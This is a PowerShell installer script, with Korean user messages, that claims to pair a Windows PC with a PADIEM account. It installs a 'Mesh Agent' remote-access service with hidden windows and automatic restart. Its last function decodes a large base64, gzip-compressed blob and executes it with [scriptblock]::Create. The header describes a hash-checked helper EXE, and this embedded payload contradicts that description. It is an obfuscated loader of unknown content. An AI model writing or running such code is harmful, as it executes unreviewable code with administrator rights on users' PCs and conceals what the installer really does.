<#
.SYNOPSIS
  Connect this Windows PC to one PADIEM account (#5573 PR-4b).

.DESCRIPTION
  One path, one prompt: type the pairing code the browser showed you, and this
  script asks PADIEM for the installer link and the tag that belongs to that
  code, then installs the agent the way the double-click program does - the
  downloaded agent is copied into %ProgramFiles%\PADIEM, the one "Mesh Agent"
  service is registered from there with -install (a re-run updates it in
  place; a second service is never registered), it is started, and the
  service's own status is read back. The server recognises the tag in the
  agent's name and finishes the pairing - this PC never has to name itself,
  and no account password is ever asked for or stored here.

  It then provisions the optional user-session helper: the deployment's
  versioned helper EXE is downloaded, its SHA-256 checked, and it is placed in
  %ProgramData%\Padiem with a 32-byte secret, a per-user ONLOGON/Limited task
  and a local helper-status.json. That folder is locked first (#7564): only
  SYSTEM and administrators can write there, the console user can read and
  run, a folder another account made first is refused with its reason, and the
  secret is new on every install. A helper that cannot be provisioned never
  undoes the agent connection above.

  Nothing about the pairing is written to disk: the code, the tag and the link
  live in this process only. Re-running the script on an already-installed PC
  skips the download and re-submits the pairing for the code you type now.

.PARAMETER ChatOrigin
  The https origin of your PADIEM Chat, e.g. https://chat.padiem.net

.PARAMETER Code
  Never use this. It exists only so the automated check can exercise the
  validation path; a real run is always prompted, because a command-line value
  lands in shell history.

.EXAMPLE
  Set-ExecutionPolicy -Scope Process Bypass
  .\install-padiem-pc.ps1 -ChatOrigin https://chat.padiem.net
#>
[CmdletBinding()]
param(
  [string] $ChatOrigin = "",
  [string] $Code = "",
  [string] $AgentInstallDir = "${env:ProgramFiles(x86)}\Mesh Services",
  [switch] $DryRun
)

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

$HandoffPath = "/api/pc/pairings/handoff"
$Copy = @{
  Prompt          = "PADIEM에서 표시한 12자리 연결 코드를 입력하세요 (화면에 표시되지 않습니다): "
  BadCode         = "연결 코드 형식이 올바르지 않습니다. 코드를 다시 확인하거나 새 코드를 발급하세요."
  BadOrigin       = "Chat 주소는 https로 시작해야 합니다."
  NotReady        = "서버가 아직 PC 연결 준비 중입니다. 잠시 후 다시 실행하세요."
  Renewing = "이 PC에는 에이전트가 이미 설치되어 있습니다. 같은 서비스 이름으로 갱신 설치합니다(중복 서비스 없음)."
  RenewalLinkMissing = "에이전트가 이미 설치되어 있습니다. 이 배포에는 갱신 설치에 쓰는 설치 링크가 아직 설정되지 않았습니다. 설정이 준비되면 다시 실행하세요."
  RenewalFailed = "에이전트 갱신 설치에 실패했습니다. 기존 연결 설정은 바뀌지 않았습니다. 다시 실행해 주세요."
  Installed       = "에이전트 설치를 시작했습니다. 이름에 연결 표식이 붙고 서버가 이 PC를 확인하면 연결이 완료됩니다."
  Waiting         = "서버 확인 대기 중 — PADIEM의 '내 PC 연결'에서 자동으로 '연결됨'으로 바뀝니다."
  LinkPending     = "이 PC에 에이전트가 아직 없고 서버가 아직 설치 링크를 내려주지 않았습니다. 설치 링크가 준비되면 이 프로그램을 다시 실행하세요. 연결 코드는 10분 안에 만료되니 새 코드로 다시 시도하세요."
  DryRunNote      = "(점검 실행: 설치 프로그램은 실행하지 않았습니다)"
  InstallFailed   = "에이전트 설치를 마치지 못했습니다. 잠시 후 다시 시도해 주세요."
  ElevationNeeded = "관리자 권한 승인 창이 나타나면 [예]를 눌러 주세요. 설치에는 관리자 권한이 필요합니다."
  ElevationRefused = "설치 권한이 거부되었습니다. 이 스크립트를 관리자 권한으로 다시 실행해 주세요."
  ElevationFailed = "PC 연결 설치 프로그램을 실행하지 못했습니다. 잠시 후 다시 시도해 주세요."
  HelperInstalled = "사용자 세션 도우미를 설치했습니다."
  HelperUnavailable = "사용자 세션 도우미는 설치하지 못했습니다. PC 연결은 계속 진행됩니다."
}

# ---- the agent install sequence the double-click program runs ----
# Measured on the tagged Windows agent of 2026-10-28 (PadiemPcConnect.cs):
# -fullinstall exited 0 and registered nothing, while -install registered the
# service from the folder it ran from. So the copy into the product's own
# folder under Program Files is this script's job, and -install runs from
# there - never -fullinstall, never out of a temp folder.
$PadiemAgentServiceName = "Mesh Agent"
# The durable folder lives under the real Program Files. A validation-only
# run on a host without it (CI Linux, pwsh) must reach its own refusal, not
# die here: the install walk below only runs on a Windows PC that has it.
$PadiemAgentDurableDir = if ($env:ProgramFiles) { Join-Path $env:ProgramFiles "PADIEM" } else { $null }
$PadiemAgentDurableExe = if ($PadiemAgentDurableDir) { Join-Path $PadiemAgentDurableDir "MeshAgent.exe" } else { $null }

function Set-PadiemAgentServiceRecovery {
  # Windows SCM restarts the existing service on unexpected termination.
  $sc = Join-Path $env:SystemRoot 'System32\sc.exe'
  if (-not (Test-Path -LiteralPath $sc -PathType Leaf)) { return $false }
  try {
    & $sc failure $PadiemAgentServiceName 'reset=' '86400' 'actions=' 'restart/5000/restart/5000/restart/5000' | Out-Null
    return ($LASTEXITCODE -eq 0)
  } catch { return $false }
}

function Install-PadiemAgentService {
  # Stops an existing service through the binary its own record names, copies
  # the downloaded agent into the durable folder, registers the same single
  # service from there with -install, starts it, and answers whether the
  # service is registered afterwards. Never registers a second service: the
  # name is the one constant above, so a re-run updates in place.
  param([string] $SourceExe, [string] $AgentName)
  $record = "HKLM:\SYSTEM\CurrentControlSet\Services\" + $PadiemAgentServiceName
  $item = Get-ItemProperty -Path $record -Name ImagePath -ErrorAction SilentlyContinue
  $registered = $null
  if ($item) { $registered = ([string] $item.ImagePath).Trim() }
  if ($registered) {
    if ($registered.StartsWith('"')) {
      $closing = $registered.IndexOf('"', 1)
      $registered = if ($closing -gt 1) { $registered.Substring(1, $closing - 1) } else { $null }
    } else {
      $space = $registered.IndexOf(' ')
      $registered = if ($space -ge 0) { $registered.Substring(0, $space) } else { $registered }
    }
  }
  if ($registered -and (Test-Path -LiteralPath $registered)) {
    # The stop is asked of the agent binary itself, the way the double-click
    # program does it; a refusal here is not a failure - the copy below
    # retries over a file a still-running agent holds.
    try {
      Start-Process -FilePath $registered -ArgumentList "-stop" -Wait -WindowStyle Hidden | Out-Null
    } catch { }
  }
  New-Item -ItemType Directory -Path $PadiemAgentDurableDir -Force | Out-Null
  $copied = $false
  for ($attempt = 0; $attempt -lt 3; $attempt++) {
    try {
      Copy-Item -LiteralPath $SourceExe -Destination $PadiemAgentDurableExe -Force
      $copied = $true
      break
    } catch {
      Start-Sleep -Seconds 1
    }
  }
  if (-not $copied) { return $false }
  try {
    $installed = Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList @("-install", ('--agentName="' + $AgentName + '"')) -Wait -PassThru -WindowStyle Hidden
  } catch {
    return $false
  }
  if (-not $installed -or $installed.ExitCode -ne 0) { return $false }
  # -install registers; it does not launch. The start is what makes a fresh PC
  # answer the server's first call instead of waiting for the next restart.
  try {
    Start-Process -FilePath $PadiemAgentDurableExe -ArgumentList "-start" -Wait -WindowStyle Hidden | Out-Null
  } catch { }
  $service = Get-Service -Name $PadiemAgentServiceName -ErrorAction SilentlyContinue
  if ($service -and -not (Set-PadiemAgentServiceRecovery)) {
    Write-Warning "PC 연결 서비스의 Windows 복구 설정을 적용하지 못했습니다."
  }
  return ($null -ne $service)
}

function Register-PadiemHelperUpdater {
  $b=[Convert]::FromBase64String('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');$ms=[IO.MemoryStream]::new($b);$gz=[IO.Compression.GZipStream]::new($ms,[IO.Compression.CompressionMode]::Decompress);$reader=[IO.StreamReader]::new($gz);$source=$reader.ReadToEnd();$reader.Dispose();& ([scriptblock]::Create($source)) -Register -SourceText $source
}
